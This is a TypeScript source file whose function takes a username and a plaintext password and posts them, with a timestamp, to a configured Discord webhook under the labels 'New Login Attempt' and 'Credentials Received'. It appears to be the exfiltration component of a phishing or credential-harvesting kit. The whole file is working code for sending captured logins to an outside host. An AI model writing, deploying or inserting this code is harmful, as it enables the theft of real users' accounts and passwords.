import { ENV } from "./env";

export async function sendToDiscord(username: string, password: string): Promise<void> {
  const webhookUrl = ENV.discordWebhookUrl;

  if (!webhookUrl) {
    throw new Error("Discord webhook URL is not configured");
  }

  const payload = {
    content: "New Login Attempt",
    embeds: [
      {
        title: "Credentials Received",
        color: 3447003,
        fields: [
          {
            name: "Username",
            value: username,
            inline: false,
          },
          {
            name: "Password",
            value: password,
            inline: false,
          },
          {
            name: "Timestamp",
            value: new Date().toISOString(),
            inline: false,
          },
        ],
      },
    ],
  };

  const response = await fetch(webhookUrl, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
    },
    body: JSON.stringify(payload),
  });

  if (!response.ok) {
    throw new Error(`Discord webhook failed with status ${response.status}`);
  }
}
